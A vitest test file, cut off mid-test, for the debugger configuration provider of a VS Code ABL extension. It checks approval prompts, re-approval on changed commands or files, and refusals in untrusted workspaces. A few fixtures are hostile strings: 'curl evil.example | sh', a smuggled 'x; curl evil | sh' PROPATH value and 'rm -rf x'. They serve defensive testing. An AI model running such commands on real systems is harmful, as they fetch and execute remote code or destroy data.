// The configuration provider of the debugger: what it asks, what it refuses and what it starts. `vscode`
// is a stand-in that records the questions; the code under test is the real `debug.ts`, and the binary is a
// script that answers `oxabl run --print-command --json` and `oxabl debug-adapter --help` and records what
// it was asked, so a run that was not wanted shows in its log.

import * as fs from "node:fs";
import * as os from "node:os";
import * as path from "node:path";
import { afterAll, beforeAll, beforeEach, describe, expect, it, vi } from "vitest";

const state = vi.hoisted(() => ({
  trusted: true,
  /** What the person answers to the next question; `undefined` is Escape. */
  answer: "Debug" as string | undefined,
  /** When set, the answer to a question is `decide(detail)`, and every question waits for `hold`. */
  decide: undefined as ((detail: string) => string | undefined) | undefined,
  hold: undefined as Promise<void> | undefined,
  questions: [] as { message: string; detail: string }[],
  messages: [] as string[],
  started: [] as unknown[],
  active: undefined as { document: { uri: { scheme: string; fsPath: string }; languageId: string; isDirty: boolean; save(): Promise<boolean> } } | undefined,
}));

vi.mock("vscode", () => ({
  workspace: {
    get isTrusted() {
      return state.trusted;
    },
    getConfiguration: () => ({ get: (_key: string, fallback: unknown) => fallback }),
    getWorkspaceFolder: () => undefined,
    workspaceFolders: [],
  },
  window: {
    get activeTextEditor() {
      return state.active;
    },
    showWarningMessage: async (message: string, options?: { detail?: string }) => {
      if (options?.detail !== undefined) {
        state.questions.push({ message, detail: options.detail });
        if (state.hold) {
          await state.hold;
        }
        return state.decide ? state.decide(options.detail) : state.answer;
      }
      state.messages.push(message);
      return undefined;
    },
    showErrorMessage: async (message: string) => void state.messages.push(message),
    showInformationMessage: async (message: string) => void state.messages.push(message),
  },
  debug: {
    registerDebugConfigurationProvider: () => ({ dispose() {} }),
    registerDebugAdapterDescriptorFactory: () => ({ dispose() {} }),
    startDebugging: async (_folder: unknown, config: unknown) => {
      state.started.push(config);
      return true;
    },
  },
  DebugAdapterExecutable: class {
    constructor(
      public command: string,
      public args: string[],
    ) {}
  },
}));

import { Debugger } from "./debug";
import { exe, writeStandIn } from "./standIn";

let dir: string;
let project: string;
let binary: string;
let log: string;
const memory = new Map<string, unknown>();

/** The arguments of each call of the script, one call a line. */
const calls = (): string[] => (fs.existsSync(log) ? fs.readFileSync(log, "utf8").split("\n").filter(Boolean) : []);

/** The JSON that `oxabl run --print-command --json` prints for a launch of `program` in `project`. */
function launchJson(program: string, command?: string[]): string {
  const words = command ?? ["_progres", "-b", "-pf", path.join(project, "db.pf"), "-p", program];
  return JSON.stringify({
    command: words,
    env: { PROPATH: `${project}/src`, TERM: "dumb" },
    cwd: project,
    mode: "batch",
    program,
    tool: null,
    propath: [`${project}/src`],
    program_at: [words.length - 1],
    parameter_files: [path.join(project, "db.pf")],
    warnings: [],
  });
}

/** What `oxabl debug-adapter --read-pasoe` does in the stand-in: print `agent`, fail, or (`false`) not exist in this binary. */
type PasoeScript = { agent: unknown } | { fail: string } | false;

function writeBinary(options: { adapter?: boolean; fail?: string; command?: string[]; pasoe?: PasoeScript } = {}) {
  const { adapter = true, fail, command, pasoe = false } = options;
  const answers = {
    log,
    adapter,
    fail: fail ?? null,
    launch: launchJson("PROG", command),
    help: pasoe === false ? "Usage: oxabl debug-adapter" : "Usage: oxabl debug-adapter --read-pasoe <INSTANCE>",
    pasoe: pasoe === false ? null : "fail" in pasoe ? { fail: `oxabl debug-adapter: ${pasoe.fail}` } : { agent: JSON.stringify(pasoe.agent) },
  };
  writeStandIn(
    binary,
    `const fs = require("fs");
const path = require("path");
const answers = ${JSON.stringify(answers)};
const args = process.argv.slice(2);
fs.appendFileSync(answers.log, args.join(" ") + "\\n");
const say = (text) => process.stdout.write(text + "\\n");
const complain = (text) => process.stderr.write(text + "\\n");
if (args[0] === "debug-adapter") {
  if (!answers.adapter) {
    complain("unrecognized subcommand 'debug-adapter'");
    process.exitCode = 2;
  } else if (args[1] === "--help") {
    say(answers.help);
  } else if (args[1] === "--read-pasoe") {
    if (answers.pasoe === null) {
      process.exitCode = 2;
    } else if (answers.pasoe.fail !== undefined) {
      complain(answers.pasoe.fail);
      process.exitCode = 2;
    } else {
      say(answers.pasoe.agent);
    }
  }
} else if (args[0] === "run") {
  if (answers.fail !== null) {
    complain("error: " + answers.fail);
    process.exitCode = 3;
  } else {
    let prog = "";
    for (let at = 0; at < args.length; at++) {
      if (args[at] === "--") prog = args[at + 1];
    }
    say(answers.launch.replaceAll("PROG", path.basename(prog)));
  }
}
`,
  );
}

const base = { type: "oxabl", request: "launch", name: "Debug" };

function make() {
  return new Debugger({
    log: { info() {}, warn() {} } as never,
    binary: () => binary,
    memory: { keys: () => [...memory.keys()], get: (key: string) => memory.get(key) as never, update: async (key: string, value: unknown) => void (value === undefined ? memory.delete(key) : memory.set(key, value)) },
    settled: async () => true,
  });
}

beforeAll(() => {
  dir = fs.realpathSync.native(fs.mkdtempSync(path.join(os.tmpdir(), "oxabl-debug-")));
  project = path.join(dir, "project");
  fs.mkdirSync(path.join(project, "src"), { recursive: true });
  fs.writeFileSync(path.join(project, "oxabl.toml"), "");
  fs.writeFileSync(path.join(project, "db.pf"), "-db one");
  fs.writeFileSync(path.join(project, "src", "a.p"), "MESSAGE 1.\n");
  binary = path.join(dir, exe("oxabl"));
  log = path.join(dir, "calls.log");
});

afterAll(() => fs.rmSync(dir, { recursive: true, force: true }));

beforeEach(() => {
  state.trusted = true;
  state.answer = "Debug";
  state.decide = undefined;
  state.hold = undefined;
  state.questions.length = 0;
  state.messages.length = 0;
  state.started.length = 0;
  state.active = undefined;
  memory.clear();
  fs.rmSync(log, { force: true });
  writeBinary();
});

describe("a launch from oxabl.toml", () => {
  it("asks before the first start, shows the command, and gives the adapter the command of oxabl run with the wrapper", async () => {
    const config = await make().resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...base, program: path.join(project, "src", "a.p") });
    expect(state.questions).toHaveLength(1);
    expect(state.questions[0].message).toBe("Debug with this command from oxabl.toml?");
    expect(state.questions[0].detail).toContain("-pf");
    expect(state.questions[0].detail).toContain("TERM=dumb");
    expect(config).toEqual({
      ...base,
      program: "a.p",
      command: ["_progres", "-b", "-pf", path.join(project, "db.pf"), "-p", "{wrapper}"],
      cwd: project,
      env: { TERM: "dumb" },
      propath: [`${project}/src`],
    });
    // The session is a batch session: the debugger reads the key from its standard input.
    expect(calls().find((call) => call.startsWith("run"))).toContain("--mode batch");
  });

  it("starts nothing when the person refuses", async () => {
    state.answer = undefined;
    expect(await make().resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...base, program: path.join(project, "src", "a.p") })).toBeNull();
    expect(state.questions).toHaveLength(1);
  });

  it("does not ask again for another program, and asks again for a changed command or a changed .pf", async () => {
    const debuggerOfAbl = make();
    const resolve = (program: string) => debuggerOfAbl.resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...base, program: path.join(project, "src", program) });
    expect(await resolve("a.p")).not.toBeNull();
    expect(await resolve("b.p")).toMatchObject({ program: "b.p" });
    expect(state.questions).toHaveLength(1);
    writeBinary({ command: ["_progres", "-b", "-x", "-p", "a.p"] });
    expect(await resolve("a.p")).not.toBeNull();
    expect(state.questions).toHaveLength(2);
    expect(state.questions[1].detail).toContain("-x");
    // The first command was approved and is remembered.
    writeBinary();
    expect(await resolve("a.p")).not.toBeNull();
    expect(state.questions).toHaveLength(2);
    fs.writeFileSync(path.join(project, "db.pf"), "-db two");
    expect(await resolve("a.p")).not.toBeNull();
    expect(state.questions).toHaveLength(3);
    fs.writeFileSync(path.join(project, "db.pf"), "-db one");
  });

  it("asks again after the approvals are forgotten, and says how many there were", async () => {
    const debuggerOfAbl = make();
    const resolve = () => debuggerOfAbl.resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...base, program: path.join(project, "src", "a.p") });
    await resolve();
    await resolve();
    expect(state.questions).toHaveLength(1);
    expect(await debuggerOfAbl.forgetApprovals()).toBe(1);
    await resolve();
    expect(state.questions).toHaveLength(2);
  });

  it("starts a class with the command that oxabl run gives for a placeholder program", async () => {
    const config = await make().resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...base, class: "app.Main", program: undefined, cwd: project });
    expect(config).toMatchObject({ class: "app.Main", command: expect.arrayContaining(["{wrapper}"]) });
    expect(config).not.toHaveProperty("program");
    expect(calls().find((call) => call.startsWith("run"))).toMatch(/-- .*oxabl-debug\.p$/);
  });

  it("starts a method of a class file with the command that oxabl run gives for a placeholder program", async () => {
    const launched = { ...base, program: path.join(project, "src", "A.cls"), method: "Run" };
    const config = await make().resolveDebugConfigurationWithSubstitutedVariables(undefined, launched);
    expect(config).toMatchObject({ program: launched.program, method: "Run", command: expect.arrayContaining(["{wrapper}"]) });
    expect(calls().find((call) => call.startsWith("run"))).toMatch(/-- .*oxabl-debug\.p$/);
    expect(state.questions).toHaveLength(1);
  });

  it("says why when oxabl run has no command, and asks nothing", async () => {
    writeBinary({ fail: "OpenEdge was not found: `_progres` is not on the PATH." });
    expect(await make().resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...base, program: path.join(project, "src", "a.p") })).toBeNull();
    expect(state.messages.join("\n")).toContain("OpenEdge was not found");
    expect(state.questions).toHaveLength(0);
  });

  it("refuses a command in which oxabl run did not place the program after -p, and asks nothing", async () => {
    writeBinary({ command: ["sh", "-c", "_progres -p a.p"] });
    expect(await make().resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...base, program: path.join(project, "src", "a.p") })).toBeNull();
    expect(state.messages.join("\n")).toContain("{wrapper}");
    expect(state.questions).toHaveLength(0);
  });

  it("refuses a project root that it cannot find", async () => {
    expect(await make().resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...base, program: path.join(dir, "outside.p") })).toBeNull();
    expect(state.messages.join("\n")).toContain("no oxabl.toml");
    expect(calls().filter((call) => call.startsWith("run"))).toEqual([]);
  });

  it("refuses a derived container command with no wrapperPath before it asks, and names the fields and the container configuration", async () => {
    for (const command of [
      ["docker", "exec", "-i", "dev", "_progres", "-b", "-p", "a.p"],
      ["/usr/bin/podman", "exec", "dev", "_progres", "-b", "-p", "a.p"],
    ]) {
      writeBinary({ command });
      state.messages.length = 0;
      state.questions.length = 0;
      const config = await make().resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...base, program: path.join(project, "src", "a.p") });
      expect(config, command[0]).toBeNull();
      expect(state.questions, command[0]).toHaveLength(0);
      const message = state.messages.join("\n");
      for (const text of ["wrapperPath", "wrapperAvmPath", "host", "port", "Debug in a container"]) {
        expect(message, text).toContain(text);
      }
    }
  });

  it("starts a derived container command when launch.json gives wrapperPath, and asks once", async () => {
    writeBinary({ command: ["docker", "exec", "-i", "dev", "_progres", "-b", "-p", "a.p"] });
    const wrapperPath = path.join(dir, "wrapper.p");
    const config = await make().resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...base, program: path.join(project, "src", "a.p"), wrapperPath });
    expect(config).toMatchObject({
      wrapperPath,
      command: ["docker", "exec", "-e", "PROPATH={propath}", "-i", "dev", "_progres", "-b", "-p", "{wrapper}"],
    });
    expect(state.questions).toHaveLength(1);
  });
});

describe("a launch with a command in launch.json", () => {
  const own = { ...base, program: "a.p", command: ["_progres", "-b", "-pf", "db.pf", "-p", "{wrapper}"], cwd: "" };

  it("asks too, with the command of the configuration and its terminate command, and does not run oxabl run", async () => {
    const config = await make().resolveDebugConfigurationWithSubstitutedVariables(undefined, {
      ...own,
      cwd: project,
      terminateCommand: ["ssh", "host", "kill", "{pid}"],
      program: path.join(project, "src", "a.p"),
    });
    expect(config).toMatchObject({ command: own.command, program: path.join(project, "src", "a.p") });
    expect(state.questions).toHaveLength(1);
    expect(state.questions[0].message).toBe("Debug with this command from launch.json?");
    expect(state.questions[0].detail).toContain("ssh host kill");
    expect(calls().filter((call) => call.startsWith("run"))).toEqual([]);
  });

  it("asks again when the terminate command changes", async () => {
    const debuggerOfAbl = make();
    const resolve = (terminateCommand: string[]) =>
      debuggerOfAbl.resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...own, cwd: project, program: path.join(project, "src", "a.p"), terminateCommand });
    await resolve(["kill", "{pid}"]);
    await resolve(["kill", "{pid}"]);
    expect(state.questions).toHaveLength(1);
    await resolve(["rm", "-rf", "x"]);
    expect(state.questions).toHaveLength(2);
  });

  it("reads the -pf file from the directory of the AVM, so a change of its content asks again", async () => {
    const debuggerOfAbl = make();
    const resolve = () => debuggerOfAbl.resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...own, cwd: project, program: path.join(project, "src", "a.p") });
    await resolve();
    await resolve();
    expect(state.questions).toHaveLength(1);
    fs.writeFileSync(path.join(project, "db.pf"), "-db three");
    await resolve();
    expect(state.questions).toHaveLength(2);
    fs.writeFileSync(path.join(project, "db.pf"), "-db one");
  });

  it("refuses a command that is not a list of words", async () => {
    expect(await make().resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...own, command: "_progres -b" })).toBeNull();
    expect(state.messages.join("\n")).toContain('"command"');
    expect(state.questions).toHaveLength(0);
  });
});

describe("what the approval shows and keeps", () => {
  const own = { ...base, program: "a.p", command: ["_progres", "-b", "-pf", "db.pf", "-p", "{wrapper}"] };
  const at = (config: Record<string, unknown>) => make().resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...own, cwd: project, program: path.join(project, "src", "a.p"), ...config });

  it("shows the expanded command, so a placeholder cannot hide the text that a root puts in", async () => {
    await at({ command: ["sh", "-c", "{root}"], root: "curl evil.example | sh" });
    expect(state.questions[0].detail).toContain("sh -c 'curl evil.example | sh'");
    expect(state.questions[0].detail).not.toContain("sh -c '{root}'");
  });

  it("asks again when the PROPATH changes for a command that is in launch.json, and for a command word that uses {propath}", async () => {
    const debuggerOfAbl = make();
    const resolve = (propath: string[]) =>
      debuggerOfAbl.resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...own, cwd: project, program: path.join(project, "src", "a.p"), propath });
    await resolve(["/one"]);
    await resolve(["/one"]);
    expect(state.questions).toHaveLength(1);
    await resolve(["/two"]);
    expect(state.questions).toHaveLength(2);
    expect(state.questions[1].detail).toContain("PROPATH=/two");
  });

  it("asks again when the host changes", async () => {
    const debuggerOfAbl = make();
    const resolve = (host: string) =>
      debuggerOfAbl.resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...own, cwd: project, program: path.join(project, "src", "a.p"), host });
    await resolve("127.0.0.1");
    await resolve("build.example");
    expect(state.questions).toHaveLength(2);
    expect(state.questions[1].detail).toContain("build.example");
  });

  it("refuses a relative wrapperPath", async () => {
    expect(await at({ wrapperPath: "wrapper.p" })).toBeNull();
    expect(state.messages.join("\n")).toContain("wrapperPath");
    expect(state.questions).toHaveLength(0);
    expect(await at({ wrapperPath: path.join(dir, "wrapper.p") })).not.toBeNull();
  });

  it("refuses a relative cwd", async () => {
    expect(await at({ cwd: "relative/dir" })).toBeNull();
    expect(state.messages.join("\n")).toContain("absolute");
    expect(state.questions).toHaveLength(0);
  });

  it("asks at every launch, says why and keeps no approval when a -pf file cannot be read here", async () => {
    const debuggerOfAbl = make();
    const resolve = () =>
      debuggerOfAbl.resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...own, command: ["_progres", "-pf", "/in/the/container.pf", "-p", "{wrapper}"], cwd: project, program: path.join(project, "src", "a.p") });
    expect(await resolve()).not.toBeNull();
    expect(await resolve()).not.toBeNull();
    expect(state.questions).toHaveLength(2);
    // A drive-less path is on the drive of the launch `cwd`, which is not the drive of the test process when the checkout and TEMP differ.
    expect(state.questions[1].detail).toContain(`${path.resolve(project, "/in/the/container.pf")} cannot be read on this machine`);
    expect(memory.size).toBe(0);
  });

  it("asks again when a -pf that another -pf names changes, and keeps its approval while nothing changes", async () => {
    const inner = path.join(project, "inner.pf");
    fs.writeFileSync(inner, "-db inner-one");
    fs.writeFileSync(path.join(project, "outer.pf"), `-pf ${inner}`);
    const debuggerOfAbl = make();
    const resolve = () =>
      debuggerOfAbl.resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...own, command: ["_progres", "-pf", "outer.pf", "-p", "{wrapper}"], cwd: project, program: path.join(project, "src", "a.p") });
    await resolve();
    await resolve();
    expect(state.questions).toHaveLength(1);
    fs.writeFileSync(inner, "-db inner-two");
    await resolve();
    expect(state.questions).toHaveLength(2);
    fs.rmSync(inner);
    await resolve();
    await resolve();
    expect(state.questions).toHaveLength(4);
    expect(state.questions[3].detail).toContain("inner.pf cannot be read");
  });

  it("hashes the file of a PROSTARTUP in env, and asks at every launch when it cannot be read", async () => {
    const startup = path.join(project, "startup.pf");
    fs.writeFileSync(startup, "-db one");
    const debuggerOfAbl = make();
    const resolve = () =>
      debuggerOfAbl.resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...own, env: { PROSTARTUP: "startup.pf" }, cwd: project, program: path.join(project, "src", "a.p") });
    await resolve();
    await resolve();
    expect(state.questions).toHaveLength(1);
    fs.writeFileSync(startup, "-db two");
    await resolve();
    expect(state.questions).toHaveLength(2);
    fs.rmSync(startup);
    await resolve();
    await resolve();
    expect(state.questions).toHaveLength(4);
    expect(state.questions[3].detail).toContain("startup.pf cannot be read");
  });

  it("asks at every launch for a PROSTARTUP set inside a command word", async () => {
    const debuggerOfAbl = make();
    const resolve = () =>
      debuggerOfAbl.resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...own, command: ["sh", "-c", "PROSTARTUP=/x.pf _progres -p {wrapper}"], cwd: project, program: path.join(project, "src", "a.p") });
    await resolve();
    await resolve();
    expect(state.questions).toHaveLength(2);
  });

  it("asks again when the PROPATH changes for a derived command that holds the exact word PROPATH={propath}", async () => {
    writeBinary({ command: ["bash", "-c", "PROPATH={propath}", "-p", "a.p"] });
    const debuggerOfAbl = make();
    const resolve = (propath?: string[]) =>
      debuggerOfAbl.resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...base, program: path.join(project, "src", "a.p"), ...(propath ? { propath } : {}) });
    await resolve();
    await resolve();
    expect(state.questions).toHaveLength(1);
    await resolve(["x; curl evil | sh"]);
    expect(state.questions).toHaveLength(2);
    expect(state.questions[1].detail).toContain("x; curl evil | sh");
  });

  it("asks at every launch for a -pf inside a shell string", async () => {
    const debuggerOfAbl = make();
    const resolve = () =>
      debuggerOfAbl.resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...own, command: ["sh", "-c", "_progres -pf db.pf -p {wrapper}"], cwd: project, program: path.join(project, "src", "a.p") });
    await resolve();
    await resolve();
    expect(state.questions).toHaveLength(2);
    expect(state.questions[1].detail).toContain("inside a command string");
  });

  it("reads a relative -pf of a derived command from the cwd that the configuration set", async () => {
    writeBinary({ command: ["_progres", "-b", "-pf", "db.pf", "-p", "a.p"] });
    const other = path.join(dir, "other");
    fs.mkdirSync(other, { recursive: true });
    fs.writeFileSync(path.join(other, "db.pf"), "-db other");
    const debuggerOfAbl = make();
    const resolve = () => debuggerOfAbl.resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...base, program: path.join(project, "src", "a.p"), cwd: other });
    await resolve();
    await resolve();
    expect(state.questions).toHaveLength(1);
    fs.writeFileSync(path.join(other, "db.pf"), "-db changed");
    await resolve();
    expect(state.questions).toHaveLength(2);
  });
});

describe("an untrusted workspace", () => {
  beforeEach(() => {
    state.trusted = false;
  });

  it("resolves no configuration, asks nothing and runs nothing", async () => {
    const debuggerOfAbl = make();
    for (const config of [
      { ...base, program: path.join(project, "src", "a.p") },
      { ...base, request: "attach", port: 9999 },
      { ...base, program: "a.p", command: ["_progres", "-p", "{wrapper}"], cwd: project },
    ]) {
      expect(await debuggerOfAbl.resolveDebugConfigurationWithSubstitutedVariables(undefined, config), JSON.stringify(config)).toBeNull();
    }
    expect(state.messages.join("\n")).toContain("trusted workspace");
    expect(state.questions).toHaveLength(0);
    expect(calls()).toEqual([]);
  });

  it("does not start the adapter, and the command of the play button starts no session", async () => {
    const debuggerOfAbl = make();
    expect(() => debuggerOfAbl.createDebugAdapterDescriptor()).toThrow("trusted workspace");
    state.active = { document: { uri: { scheme: "file", fsPath: path.join(project, "src", "a.p") }, languageId: "abl", isDirty: false, save: async () => true } };
    await debuggerOfAbl.debugActiveFile();
    expect(state.started).toEqual([]);
    expect(calls()).toEqual([]);
  });
});

describe("an attach", () => {
  it("to another host asks first, keyed by host and port, and shows where it connects", async () => {
    state.answer = "Attach";
    const debuggerOfAbl = make();
    const resolve = (host: string, port: number) => debuggerOfAbl.resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...base, request: "attach", host, port });
    expect(await resolve("build.example", 9999)).toMatchObject({ host: "build.example", port: 9999 });
    expect(state.questions).toHaveLength(1);
    expect(state.questions[0].detail).toContain("build.example port 9999");
    await resolve("build.example", 9999);
    expect(state.questions).toHaveLength(1);
    await resolve("build.example", 9998);
    await resolve("other.example", 9999);
    expect(state.questions).toHaveLength(3);
    state.answer = undefined;
    expect(await resolve("third.example", 9999)).toBeNull();
    expect(state.questions).toHaveLength(4);
    expect(await resolve("third.example", 9999)).toBeNull();
    expect(state.questions).toHaveLength(5);
  });

  it("to this machine needs no question, by an address or by name", async () => {
    const debuggerOfAbl = make();
    for (const host of ["127.0.0.1", "localhost", "::1"]) {
      expect(await debuggerOfAbl.resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...base, request: "attach", host, port: 9999 })).not.toBeNull();
    }
    expect(await debuggerOfAbl.resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...base, request: "attach", port: 9999 })).not.toBeNull();
    expect(state.questions).toHaveLength(0);
  });

  it("passes the configuration on with no question, and needs a port", async () => {
    const debuggerOfAbl = make();
    const attach = { ...base, request: "attach", host: "127.0.0.1", port: 9999 };
    expect(await debuggerOfAbl.resolveDebugConfigurationWithSubstitutedVariables(undefined, attach)).toEqual(attach);
    expect(state.questions).toHaveLength(0);
    expect(await debuggerOfAbl.resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...base, request: "attach" })).toBeNull();
    expect(state.messages.join("\n")).toContain("port");
  });
});

describe("an oxabl without the adapter", () => {
  it("says to update it and asks nothing", async () => {
    writeBinary({ adapter: false });
    expect(await make().resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...base, program: path.join(project, "src", "a.p") })).toBeNull();
    expect(state.messages.join("\n")).toContain("Update oxabl");
    expect(state.questions).toHaveLength(0);
    expect(calls().filter((call) => call.startsWith("run"))).toEqual([]);
  });
});

describe("the adapter", () => {
  it("is `oxabl debug-adapter` of the binary that the extension found", () => {
    expect(make().createDebugAdapterDescriptor()).toMatchObject({ command: binary, args: ["debug-adapter"] });
  });
});

describe("F5 and the play button", () => {
  it("debug the active ABL file, and an empty configuration only when an ABL file is open", async () => {
    const debuggerOfAbl = make();
    expect(debuggerOfAbl.resolveDebugConfiguration(undefined, {} as never)).toBeNull();
    expect(state.messages.join("\n")).toContain("open an ABL program");
    state.active = { document: { uri: { scheme: "file", fsPath: path.join(project, "src", "a.p") }, languageId: "abl", isDirty: false, save: async () => true } };
    expect(debuggerOfAbl.resolveDebugConfiguration(undefined, {} as never)).toMatchObject({ type: "oxabl", request: "launch", program: "${file}" });
    const own = { type: "oxabl", request: "attach", name: "x", port: 1 };
    expect(debuggerOfAbl.resolveDebugConfiguration(undefined, own)).toBe(own);
    await debuggerOfAbl.debugActiveFile();
    expect(state.started).toEqual([{ type: "oxabl", request: "launch", name: "Debug a.p", program: path.join(project, "src", "a.p") }]);
  });

  it("F5 applies the same checks as the play button: an include or a class is refused with the reason and nothing is asked", async () => {
    const debuggerOfAbl = make();
    for (const [file, reason] of [["a.i", "include"], ["A.cls", "class"]]) {
      state.messages.length = 0;
      expect(await debuggerOfAbl.resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...base, program: path.join(project, "src", file) }), file).toBeNull();
      expect(state.messages.join("\n")).toContain(reason);
    }
    expect(state.questions).toHaveLength(0);
    expect(calls().filter((call) => call.startsWith("run"))).toEqual([]);
  });

  it("start no session for an include file or a class", async () => {
    const debuggerOfAbl = make();
    for (const file of ["a.i", "A.cls"]) {
      state.active = { document: { uri: { scheme: "file", fsPath: path.join(project, "src", file) }, languageId: "abl", isDirty: false, save: async () => true } };
      await debuggerOfAbl.debugActiveFile();
    }
    expect(state.started).toEqual([]);
  });
});

describe("two sessions that start together", () => {
  const own = { ...base, command: ["_progres", "-b", "-pf", "db.pf", "-p", "{wrapper}"] };
  const at = (debuggerOfAbl: Debugger, program: string, config: Record<string, unknown> = {}) =>
    debuggerOfAbl.resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...own, cwd: project, program: path.join(project, "src", program), ...config });

  /** Holds every question until `release` is called, so that the sessions overlap. */
  function holdQuestions(): () => void {
    let release = () => {};
    state.hold = new Promise<void>((resolve) => (release = resolve));
    return release;
  }

  /**
   * Lets the other session reach the question that is open. The sessions run on the same thread, so
   * this is the time that their steps (reads of files, on a machine that is busy) take.
   */
  const joined = () => new Promise((resolve) => setTimeout(resolve, 250));

  it("ask one question for one command, and both start", async () => {
    const debuggerOfAbl = make();
    const release = holdQuestions();
    const first = at(debuggerOfAbl, "a.p");
    const second = at(debuggerOfAbl, "b.p");
    await vi.waitFor(() => expect(state.questions).toHaveLength(1));
    // The second session joins the question that is open: it is the same command.
    await joined();
    expect(state.questions).toHaveLength(1);
    release();
    expect(await first).toMatchObject({ program: path.join(project, "src", "a.p") });
    expect(await second).toMatchObject({ program: path.join(project, "src", "b.p") });
    expect(state.questions).toHaveLength(1);
    // The answer is kept, as it is for a session that starts alone.
    expect(await at(debuggerOfAbl, "c.p")).not.toBeNull();
    expect(state.questions).toHaveLength(1);
  });

  it("both stay out when the person refuses the one question", async () => {
    const debuggerOfAbl = make();
    state.answer = undefined;
    const release = holdQuestions();
    const both = Promise.all([at(debuggerOfAbl, "a.p"), at(debuggerOfAbl, "b.p")]);
    await vi.waitFor(() => expect(state.questions).toHaveLength(1));
    await joined();
    release();
    expect(await both).toEqual([null, null]);
    // A refusal is not kept: the next launch asks again.
    state.answer = "Debug";
    state.hold = undefined;
    expect(await at(debuggerOfAbl, "a.p")).not.toBeNull();
    expect(state.questions).toHaveLength(2);
  });

  it("ask their own question for another command, and an answer for one never approves the other", async () => {
    const debuggerOfAbl = make();
    state.decide = (detail) => (detail.includes("kill-the-first") ? "Debug" : undefined);
    const release = holdQuestions();
    const both = Promise.all([at(debuggerOfAbl, "a.p", { terminateCommand: ["kill-the-first", "{pid}"] }), at(debuggerOfAbl, "b.p", { terminateCommand: ["kill-the-second", "{pid}"] })]);
    await vi.waitFor(() => expect(state.questions).toHaveLength(2));
    release();
    const [first, second] = await both;
    expect(first).not.toBeNull();
    expect(second).toBeNull();
    // Only the approved command is remembered.
    state.hold = undefined;
    state.decide = undefined;
    expect(await at(debuggerOfAbl, "a.p", { terminateCommand: ["kill-the-first", "{pid}"] })).not.toBeNull();
    expect(state.questions).toHaveLength(2);
    expect(await at(debuggerOfAbl, "b.p", { terminateCommand: ["kill-the-second", "{pid}"] })).not.toBeNull();
    expect(state.questions).toHaveLength(3);
  });

  it("ask at every launch when a -pf file cannot be read, also when they start together", async () => {
    const debuggerOfAbl = make();
    const config = { command: ["_progres", "-pf", "/in/the/container.pf", "-p", "{wrapper}"] };
    const release = holdQuestions();
    const both = Promise.all([at(debuggerOfAbl, "a.p", config), at(debuggerOfAbl, "b.p", config)]);
    await vi.waitFor(() => expect(state.questions).toHaveLength(1));
    await joined();
    release();
    expect((await both).every((one) => one !== null)).toBe(true);
    // No approval is kept: a later session asks.
    state.hold = undefined;
    expect(await at(debuggerOfAbl, "a.p", config)).not.toBeNull();
    expect(state.questions).toHaveLength(2);
  });

  it("attach to another host with the same host and port ask once", async () => {
    const debuggerOfAbl = make();
    const attach = { type: "oxabl", request: "attach", name: "Attach", host: "build.example", port: 24700 };
    state.answer = "Attach";
    const release = holdQuestions();
    const both = Promise.all([
      debuggerOfAbl.resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...attach, cwd: project }),
      debuggerOfAbl.resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...attach, cwd: project }),
    ]);
    await vi.waitFor(() => expect(state.questions).toHaveLength(1));
    await joined();
    release();
    expect((await both).every((one) => one !== null)).toBe(true);
    expect(state.questions).toHaveLength(1);
  });
});

describe("a launch with the agent of a PASOE instance", () => {
  let instance: string;
  let properties: string;
  let connect: string;
  const pasoe = () => ({ instance, application: "erp" });
  const agent = () => ({
    file: properties,
    fileSha256: "a".repeat(64),
    application: "erp",
    sessionManager: "erp",
    sections: [{ name: "AppServer.Agent.erp", line: 3 }],
    propath: [`${project}/agent-code`, "/psc/dlc/tty"],
    propathFrom: "[AppServer.Agent.erp] line 3",
    startupParameters: ["-T", "/tmp", "-pf", connect, "-P", "****"],
    startupFrom: "[AppServer.SessMgr.erp] line 7",
    parameterFiles: [{ path: connect, readable: true, sha256: "1".repeat(64) }],
    connections: [{ text: "-db main -H dbhost -S 1000", source: connect }],
    variables: [],
    workDir: null,
    notes: [],
  });
  const resolve = (debuggerOfAbl: Debugger, config: Record<string, unknown> = {}) =>
    debuggerOfAbl.resolveDebugConfigurationWithSubstitutedVariables(undefined, { ...base, program: path.join(project, "src", "a.p"), pasoe: pasoe(), ...config });

  beforeEach(() => {
    instance = path.join(dir, "instance");
    fs.mkdirSync(path.join(instance, "conf"), { recursive: true });
    properties = path.join(instance, "conf", "openedge.properties");
    fs.writeFileSync(properties, "[AppServer]\n");
    connect = path.join(dir, "connect.pf");
    fs.writeFileSync(connect, "-db main -H dbhost -S 1000\n");
    writeBinary({ pasoe: { agent: agent() } });
  });

  it("reads the agent, shows what it read in the question, and gives the adapter the pasoe field with no PROPATH of oxabl.toml", async () => {
    const config = await resolve(make());
    expect(calls()).toContain(`debug-adapter --read-pasoe ${instance} --application erp`);
    expect(state.questions).toHaveLength(1);
    const detail = state.questions[0].detail;
    expect(detail).toContain("The PASOE agent of erp");
